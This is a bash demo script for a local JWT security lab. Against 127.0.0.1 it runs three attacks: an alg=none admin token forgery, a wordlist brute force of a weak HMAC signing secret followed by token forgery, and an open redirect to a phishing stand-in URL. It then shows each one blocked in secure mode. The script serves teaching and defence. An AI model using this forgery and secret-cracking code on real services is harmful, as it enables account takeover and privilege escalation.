#!/usr/bin/env bash
# Demo attacks for token-abuse-playground.
#
# Starts the lab locally, runs three attacks in vulnerable mode (they succeed),
# then repeats them in secure mode (they are blocked). Everything in this
# script targets 127.0.0.1 only.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
cd "$ROOT"

PORT="${PIAP_DEMO_PORT:-8765}"
BASE="http://127.0.0.1:${PORT}"
PYTHON="${PYTHON:-python3}"
SERVER_PID=""

wait_for_lab() {
  for _ in $(seq 1 100); do
    if curl -sf "${BASE}/api/meta" > /dev/null 2>&1; then
      return 0
    fi
    sleep 0.2
  done
  echo "lab did not start on port ${PORT}" >&2
  exit 1
}

start_lab() {
  local mode="$1"
  PIAP_SECURE_MODE=$([ "$mode" = "secure" ] && echo 1 || echo 0) \
    "$PYTHON" -m uvicorn app:app --host 127.0.0.1 --port "$PORT" --log-level warning &
  SERVER_PID=$!
  wait_for_lab
}

stop_lab() {
  if [ -n "$SERVER_PID" ]; then
    kill "$SERVER_PID" 2>/dev/null || true
    wait "$SERVER_PID" 2>/dev/null || true
    SERVER_PID=""
  fi
}
trap stop_lab EXIT

report() {
  local label="$1" code="$2" mode="$3" verdict
  if [ "$mode" = "vulnerable" ]; then
    case "$code" in
      200) verdict="exploit worked (HTTP 200)" ;;
      *) verdict="unexpected (HTTP ${code})" ;;
    esac
  else
    case "$code" in
      400|401|403) verdict="blocked (HTTP ${code})" ;;
      *) verdict="unexpected (HTTP ${code})" ;;
    esac
  fi
  printf '  [%s]\n' "$label"
  printf '      -> %s\n' "$verdict"
}

crack_weak_secret() {
  "$PYTHON" - "$1" <<'PYEOF'
import base64, hashlib, hmac, sys

token = sys.argv[1]
head, body, sig = token.split(".")
expected = base64.urlsafe_b64decode(sig + "=" * (-len(sig) % 4))
with open("scripts/wordlist.txt", encoding="utf-8") as handle:
    for line in handle:
        word = line.strip()
        if not word:
            continue
        candidate = hmac.new(word.encode(), f"{head}.{body}".encode(), hashlib.sha256).digest()
        if hmac.compare_digest(candidate, expected):
            print(word)
            break
PYEOF
}

run_attacks() {
  local mode="$1"
  echo
  echo "== token-abuse-playground demo: ${mode} mode (${BASE}) =="

  # Attack 1: alg=none admin forgery.
  local none_token code
  none_token="$("$PYTHON" scripts/forge_token.py --alg none --claim sub=alice --claim role=admin --exp-offset 600)"
  code="$(curl -s -o /dev/null -w '%{http_code}' -X POST "${BASE}/challenges/alg-none/admin" \
    -H "Authorization: Bearer ${none_token}")"
  report "1: alg=none forged admin token" "$code" "$mode"

  # Attack 2: weak HMAC secret brute force, then an admin forgery.
  local issued secret forged
  issued="$(curl -s "${BASE}/challenges/weak-hmac-secret/token" \
    | "$PYTHON" -c 'import sys, json; print(json.load(sys.stdin)["access_token"])')"
  secret="$(crack_weak_secret "$issued")"
  forged="$("$PYTHON" scripts/forge_token.py --secret "${secret}" \
    --claim sub=attacker --claim role=admin --exp-offset 600)"
  code="$(curl -s -o /dev/null -w '%{http_code}' -X POST "${BASE}/challenges/weak-hmac-secret/admin" \
    -H "Authorization: Bearer ${forged}")"
  if [ -n "$secret" ]; then
    printf '  [2: recovered signing secret: %s]\n' "$secret"
  fi
  report "2: weak HMAC secret brute force" "$code" "$mode"

  # Attack 3: post-logout open redirect.
  local location result
  location="$(curl -s -o /dev/null -w '%{redirect_url}' \
    "${BASE}/logout?post_logout_redirect_uri=https://evil.example/phish")"
  if [ "$mode" = "vulnerable" ]; then
    if [ "$location" = "https://evil.example/phish" ]; then
      result="exploit worked (redirects to https://evil.example/phish)"
    else
      result="unexpected Location: ${location:-none}"
    fi
  else
    if [ -z "$location" ]; then
      result="blocked (no redirect issued, HTTP 400)"
    else
      result="unexpected Location: ${location}"
    fi
  fi
  printf '  [3: post-logout open redirect]\n'
  printf '      -> %s\n' "$result"
}

echo "token-abuse-playground attack demo"
echo "All traffic stays on 127.0.0.1:${PORT}."

start_lab vulnerable
run_attacks vulnerable
stop_lab

start_lab secure
run_attacks secure
stop_lab

echo
echo "Done. Vulnerable mode: exploits succeed. Secure mode: same attacks blocked."
